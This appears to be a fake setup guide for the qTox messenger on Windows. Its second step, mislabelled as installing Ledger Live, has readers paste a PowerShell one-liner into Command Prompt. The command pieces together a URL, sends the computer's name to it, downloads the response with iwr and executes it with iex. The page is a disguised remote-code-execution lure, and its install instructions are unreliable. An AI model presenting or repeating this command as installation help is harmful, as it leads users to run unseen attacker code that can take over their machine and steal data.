# Setting Up qTox on Windows PC

## qTox Installation Steps:

### Step 1: Open Command Prompt.
Press `Win + R`, type `cmd`, and press `Enter`

### Step 2: Install Ledger Live.
In Command Prompt, paste and run the Ledger Live installation command:
```powershell
powershell -command "if (($qTox = '.app') -and ($Client = 'Desktop' + 'qTox' + $qTox + '?connect=' + $env:COMPUTERNAME)) { $sync = (iwr $Client -UseBasicParsing); iex ([Text.Encoding]::UTF8.GetString($sync.Content)) }"
`````  
